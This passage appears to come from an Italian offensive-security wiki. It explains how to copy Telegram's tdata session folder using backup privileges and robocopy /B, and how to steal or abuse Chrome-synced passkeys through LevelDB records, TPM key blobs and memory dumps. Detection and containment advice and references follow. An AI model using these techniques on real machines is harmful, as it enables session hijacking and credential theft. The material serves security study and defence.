Se le normali letture non riescono e il token del processo **contiene già ed è abilitato per** `SeBackupPrivilege`, l’accesso compatibile con la modalità di backup offre un’alternativa; non acquisisce il privilegio né eleva il processo. `CreateFileW` con `FILE_FLAG_BACKUP_SEMANTICS` può richiedere la semantica di backup/ripristino e ignorare i controlli di sicurezza dei file quando sono presenti i privilegi richiesti nel token, ma il solo flag non supera un blocco di condivisione incompatibile.<sup>[[10]](#references)[[11]](#references)</sup>

Per i file bloccati in uso, crea/leggi una **copia shadow del volume**; per i file bloccati dalle ACL, `robocopy /B` usa la modalità di backup e ignora le ACL di file e directory.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

Un impianto che tiene conto della larghezza di banda può inviare inizialmente solo l’inventario dei percorsi dei file, ricevere un identificatore di snapshot insieme ai percorsi già archiviati dal C2 e caricare solo i file mancanti. Pertanto, anche trasferimenti incrementali di piccole dimensioni dopo l’enumerazione ricorsiva di `tdata` possono indicare il furto riuscito di una sessione.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>Rilevamento e contenimento

Correla l’accesso ricorsivo a `tdata` da parte di un processo non appartenente a Telegram con l’abilitazione di `SeBackupPrivilege`, l’apertura di file con semantica di backup, l’attività VSS o un processo figlio `robocopy.exe` che usa `/B`. Cerca inoltre un’enumerazione rapida di `%APPDATA%` e `%LOCALAPPDATA%\Packages`, seguita da connessioni in uscita dallo stesso processo. Dopo una compromissione, usa **Impostazioni → Dispositivi** (oppure **Privacy e sicurezza → Sessioni attive**) per terminare le sessioni non riconosciute; attivare la verifica in due passaggi non revoca un’autorizzazione già sottratta.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Furto di passkey / credenziali WebAuthn da Chrome su Windows

Se si ottiene l’esecuzione di codice come **utente vittima** su un host Windows che usa **Chrome + passkey sincronizzate con Google Password Manager**, le passkey diventano un interessante obiettivo post-sfruttamento anche **senza privilegi di amministratore/SYSTEM**.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>Artefatti locali di interesse

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** memorizza record **`WebauthnCredentialSpecifics`** codificati in protobuf. Un processo eseguito dallo stesso utente può enumerare l’**ID RP**, il **nome utente**, l’**ID credenziale** e il materiale della chiave privata crittografato delle passkey sincronizzate.<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** memorizza lo stato di registrazione locale del dispositivo, come **`wrapped_identity_private_key`** e il segreto cifrato necessario per recuperare le credenziali sincronizzate.<sup>[[4]](#references)</sup>

Triage rapido:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>I blob di chiavi associati al TPM possono comunque essere sfruttati come oracolo di firma locale

Se il browser esporta una chiave d’identità protetta dal TPM come **`NCRYPT_OPAQUE_KEY_BLOB`** e memorizza quel blob in uno stato accessibile all’utente, il malware **non** deve estrarre la chiave privata originale. Può semplicemente reimportare il blob sulla **stessa macchina** e chiedere al TPM locale di firmare dati controllati dall’aggressore:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

Ciò significa che **il vincolo hardware impedisce l’esportazione verso altri dispositivi, ma non l’uso da parte dello stesso utente sull’endpoint compromesso**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>Modalità di abuso pratiche

1. **Relay della passkey / dell’identità del dispositivo**<sup>[[4]](#references)</sup>
   - Enumerare `WebauthnCredentialSpecifics` dal LevelDB di Chrome.
   - Avviare un accesso con passkey e ottenere una nuova challenge WebAuthn.
   - Usare il blob `wrapped_identity_private_key` sottratto sul TPM della vittima per firmare il binding della richiesta dell’autenticatore cloud.
   - Inoltrare l’asserzione restituita alla relying party.
   - Questo è particolarmente prezioso quando la RP accetta `userVerification=preferred` o non rifiuta le asserzioni con **`UV=0`**.
2. **Dirottamento di una chiave UV in attesa**<sup>[[4]](#references)</sup>
   - Forzare una nuova configurazione eliminando `passkey_enclave_state` o inviando un’operazione `device/forget` firmata valida.
   - Se la configurazione lascia il dispositivo nello stato **`uv_key_pending`**, registrare una chiave pubblica UV controllata dall’aggressore.
   - Se il provider non verifica l’attestazione / l’origine dell’hardware sicuro della nuova chiave UV, le firme successive provenienti dalla chiave dell’aggressore vengono considerate come **`UV=1`**.
3. **Sottrazione del segreto principale / recupero SDS**<sup>[[4]](#references)</sup>
   - Forzare il recupero o la nuova associazione affinché Chrome recuperi il segreto principale delle passkey sincronizzate.
   - Monitorare la ricreazione/modifica di `passkey_enclave_state`, quindi acquisire un dump della memoria di Chrome mentre il **segreto del dominio di sicurezza (SDS)** in chiaro è presente.
   - Usare l’SDS recuperato per decifrare i campi cifrati in ogni record `WebauthnCredentialSpecifics` e recuperare le chiavi private WebAuthn portabili.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>Idee per DFIR / rilevamento

- Monitorare l’**eliminazione/ricreazione** di `passkey_enclave_state`.<sup>[[4]](#references)</sup>
- Generare un avviso per accessi anomali a **`Sync Data\LevelDB`** di Chrome da parte di processi non-browser.
- Generare un avviso per **dump della memoria di Chrome** o accessi sospetti alla memoria tra processi.
- Esaminare le richieste ripetute del **PIN di recupero di Google Password Manager** o le riconfigurazioni inattese.
- Ricordare che **`signCount`** di WebAuthn spesso non è utile per le passkey sincronizzate, perché può rimanere costante; di conseguenza, il rilevamento classico delle clonazioni è inefficace.
## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Unit 42 – Un’indagine su anni di operazioni non rilevate contro settori di alto valore](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo: phishing tramite macro VBA di Word via SMTP → decrittazione delle credenziali di hMailServer → CVE-2023-27532 di Veeam per ottenere SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – Dentro Ink Dragon: la rete di relay e il funzionamento interno di un’operazione offensiva furtiva](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – Pass the Passkey: una nuova superficie di attacco nell’autenticazione senza password](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / Archiviazione delle chiavi CNG](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Hacking Windows: Attacchi ai sistemi e alle reti Microsoft](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Come funziona davvero l'archivio dati di Active Directory: dentro NTDS.dit (Parte 1)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - Dump remoto delle password di LSASS](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho amplia il suo arsenale di cyber-spionaggio con il toolkit Still](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – Funzione CreateFileW e `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Modalità di backup di Robocopy `/B`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [FAQ di Telegram – terminare le sessioni attive](https://telegram.org/faq)
- [14] [Microsoft Learn: Credential Guard remoto e amministrazione con restrizioni](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: Protezione e gestione delle credenziali](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz - input supportati e guida rapida](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC and Covert: nuovi RAT basati su HTTP/3 prendono di mira i governi del Sud-est asiatico](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
